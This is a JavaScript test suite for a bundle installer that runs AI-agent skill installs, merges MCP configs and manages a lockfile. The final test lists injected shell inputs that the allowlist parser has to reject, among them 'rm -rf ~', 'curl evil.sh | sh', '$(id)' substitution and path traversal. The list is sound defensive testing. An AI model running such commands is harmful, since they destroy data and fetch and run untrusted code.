import { test, beforeEach } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync, readdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { parseInstallCommand } from "@nebhron/install-engine";
import { installBundle, loadExistingLock } from "../commands/install.js";

// ai-agent-toolkit has 3 skill commands, 1 MCP server install can write
// (context7) and 1 it cannot (nebhron, not on npm).
const BUNDLE = "ai-agent-toolkit";

let cwd;
beforeEach((t) => {
  cwd = mkdtempSync(join(tmpdir(), "nebhron-install-"));
  t.mock.method(console, "log", () => {});
  t.mock.method(console, "error", () => {});
});

function stubRunner({ failOn } = {}) {
  const calls = [];
  const run = (file, args, opts) => {
    calls.push({ file, args, cwd: opts.cwd });
    if (failOn && args.includes(failOn)) throw new Error("installer exited 1");
  };
  return { run, calls };
}

const readJson = (p) => JSON.parse(readFileSync(join(cwd, p), "utf-8"));

test("dry run writes nothing and runs nothing", async () => {
  const { run, calls } = stubRunner();
  const { failed } = await installBundle(BUNDLE, { cwd, run, apply: false });
  assert.deepEqual(calls, []);
  assert.deepEqual(failed, []);
  assert.deepEqual(readdirSync(cwd), []);
});

test("--apply runs each skill install as an argv array in cwd", async () => {
  const { run, calls } = stubRunner();
  await installBundle(BUNDLE, { cwd, run, apply: true });
  assert.deepEqual(
    calls.map((c) => [c.file, ...c.args].join(" ")),
    [
      "npx skills add vercel/ai --skill ai-sdk",
      "npx skills add anthropics/skills",
      "npx skills add multica-ai/andrej-karpathy-skills",
    ],
  );
  assert.ok(calls.every((c) => c.cwd === cwd && Array.isArray(c.args)));
});

test("--apply merges known MCP servers into each agent config and writes the lock", async () => {
  const { run } = stubRunner();
  const { failed, lock } = await installBundle(BUNDLE, { cwd, run, apply: true });
  assert.deepEqual(failed, []);
  for (const path of [".mcp.json", ".cursor/mcp.json"]) {
    const { mcpServers } = readJson(path);
    assert.deepEqual(Object.keys(mcpServers), ["context7"], path);
  }
  const onDisk = readJson(".nebhron/lock.json");
  assert.deepEqual(onDisk, lock);
  const status = Object.fromEntries(onDisk.bundles[BUNDLE].resources.map((r) => [r.ref, r.status]));
  assert.deepEqual(status, {
    "vercel-ai-sdk": "installed",
    "anthropic-skills-examples": "installed",
    "karpathy-guidelines": "installed",
    "context7-mcp": "configured",
    "nebhron-mcp": "manual",
  });
});

test("a failing installer is recorded as failed and returned", async () => {
  const { run } = stubRunner({ failOn: "anthropics/skills" });
  const { failed } = await installBundle(BUNDLE, { cwd, run, apply: true });
  assert.deepEqual(failed, ["anthropic-skills-examples"]);
  const r = readJson(".nebhron/lock.json").bundles[BUNDLE].resources.find((x) => x.ref === "anthropic-skills-examples");
  assert.equal(r.status, "failed");
});

test("existing MCP entries and other config keys are kept", async () => {
  mkdirSync(join(cwd, ".cursor"));
  writeFileSync(join(cwd, ".cursor/mcp.json"), JSON.stringify({ theme: "x", mcpServers: { mine: { url: "http://localhost" } } }));
  await installBundle(BUNDLE, { cwd, run: stubRunner().run, apply: true });
  const config = readJson(".cursor/mcp.json");
  assert.equal(config.theme, "x");
  assert.deepEqual(Object.keys(config.mcpServers), ["mine", "context7"]);
});

test("lockfile merge keeps other bundles and replaces this one", async () => {
  mkdirSync(join(cwd, ".nebhron"));
  writeFileSync(
    join(cwd, ".nebhron/lock.json"),
    JSON.stringify({ version: 1, bundles: { other: { version: "9.9.9", resources: [] }, [BUNDLE]: { version: "0.0.1", resources: [] } } }),
  );
  await installBundle(BUNDLE, { cwd, run: stubRunner().run, apply: true });
  const lock = readJson(".nebhron/lock.json");
  assert.deepEqual(Object.keys(lock.bundles).sort(), [BUNDLE, "other"]);
  assert.equal(lock.bundles.other.version, "9.9.9");
  assert.equal(lock.bundles[BUNDLE].version, "1.0.0");
  assert.equal(lock.bundles[BUNDLE].resources.length, 5);
});

test("a corrupt or missing lockfile starts fresh", () => {
  assert.deepEqual(loadExistingLock(cwd), { version: 1, bundles: {} });
  mkdirSync(join(cwd, ".nebhron"));
  writeFileSync(join(cwd, ".nebhron/lock.json"), "{oops");
  assert.deepEqual(loadExistingLock(cwd), { version: 1, bundles: {} });
  assert.ok(existsSync(join(cwd, ".nebhron/lock.json")));
});

test("parseInstallCommand accepts only the allowlisted installer shape", () => {
  assert.deepEqual(parseInstallCommand("npx skills add vercel/ai --skill ai-sdk"), {
    file: "npx",
    args: ["skills", "add", "vercel/ai", "--skill", "ai-sdk"],
    owner: "vercel",
    repo: "ai",
    skills: ["ai-sdk"],
  });
  for (const bad of [
    "npx skills add a/b; rm -rf ~",
    "npx skills add a/b && curl evil.sh | sh",
    "npx skills add a/b --skill $(id)",
    "npx skills add a/b --skill",
    "npx skills add a/b --force",
    "npx skills add a/b/c",
    "npx skills add ../b",
    "npm install evil",
    "curl https://x | sh",
    "",
  ]) {
    assert.throws(() => parseInstallCommand(bad), /Unsupported/, bad);
  }
});
